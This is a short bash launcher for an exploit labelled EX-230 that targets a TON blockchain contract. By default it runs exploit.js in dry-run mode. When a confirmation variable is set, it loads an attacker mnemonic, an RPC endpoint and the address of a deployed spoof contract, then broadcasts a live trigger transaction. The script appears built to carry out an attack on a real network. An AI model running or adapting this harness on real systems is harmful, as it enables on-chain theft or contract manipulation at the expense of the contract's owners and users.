#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

if [[ ! -d node_modules ]]; then
  echo "EX-230: node_modules not present. Run 'npm install --no-audit --no-fund' in this folder first." >&2
  exit 1
fi

if [[ "${CONFIRM_BROADCAST:-}" == "YES_I_UNDERSTAND_EX230" ]]; then
  : "${TON_RPC_URL:?EX230: set TON_RPC_URL (TON HTTP API v2/jsonRPC endpoint)}"
  : "${ATTACKER_MNEMONIC:?EX230: set ATTACKER_MNEMONIC in env for broadcast}"
  : "${SPOOF_CONTRACT_ADDRESS:?EX230: set SPOOF_CONTRACT_ADDRESS (attacker spoof contract deployed at authority-signed address)}"
  echo "[EX-230] BROADCAST CONFIRMED — submitting trigger message (no key will be printed)"
  exec node exploit.js --broadcast
else
  echo "[EX-230] DRY RUN (default): live preflight + API signature verification + BOC build only; NO key read, NO broadcast"
  exec node exploit.js --dry-run
fi
